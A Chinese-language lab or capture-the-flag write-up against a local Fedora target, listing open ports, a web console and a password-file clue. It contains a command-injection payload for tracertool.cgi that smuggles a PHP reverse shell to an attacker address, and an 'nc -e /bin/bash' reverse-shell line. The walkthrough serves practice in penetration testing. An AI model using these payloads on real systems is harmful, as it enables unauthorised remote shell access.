# information靶场

fedora

ip`192.168.164.161`

端口以及服务

21（ftp） 22? 80（http) 9090(http) 13337? **22222（ssh）**60000?

# 网站2

[http://192.168.164.161:9090/](http://192.168.164.161:9090/)

![](../../assets/1784622660517-c1a8027d-9c06-4b14-bc1-f8926e82.png)

以上是firefox内核浏览器界面，有bug

换用chrome

![](../../assets/1784623397854-ab9fcd08-7f97-4fe1-948-35f06877.png)

  

```
 if (authorized.indexOf("password") !== -1)
            id("authorized-input").checked = true;
```

查看页面源代码，有非常多的内容，其中有flag

![](../../assets/1784622832473-3db2989c-d049-4419-b58-d7259768.png)

```
os-release":{"NAME":"Fedora","ID":"fedora","PRETTY_NAME":"Fedora 26 (Server Edition)"
```

  

请求头添加

`Authorization: Basic`

  

发现要使用https

尝试添加js代码使登录框完整，点击login，bp未能抓到包

---

  

# 网站1

访问http://192.168.164.161/passwords/

有两个文件

![](../../assets/1784623189981-b9d53b5d-4365-465d-bde-7e5cb31d.png)

以及一个提示 `Wow Morty real clever. Storing passwords in a file called passwords.html? You've really done it this time Morty. Let me at least hide them.. I'd delete them entirely but I know you'd go bitching to your mom. That's the last thing I need.`

访问robot.txt发现线索

`[http://192.168.164.161/cgi-bin/tracertool.cgi](http://192.168.164.161/cgi-bin/tracertool.cgi)`

![](../../assets/1784634998334-097731c1-5b7e-49e2-913-6089b940.png)

```
?ip=192.168.164.151; php -r '$sock=fsockopen("192.168.164.151",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
```

nc反弹成功

```
nc -e /bin/bash  192.168.164.151 4444
```

```
ls -la root_shell.cgi tracertool.cgi
  file root_shell.cgi
  cat root_shell.cgi
```

  

![](../../assets/1784637344493-140a7ef8-f1ba-4676-97d-fc14aef4.png)

  

  

![](../../assets/1784637513151-763e8fa7-8e22-4e22-8dd-ee9b6a94.png)
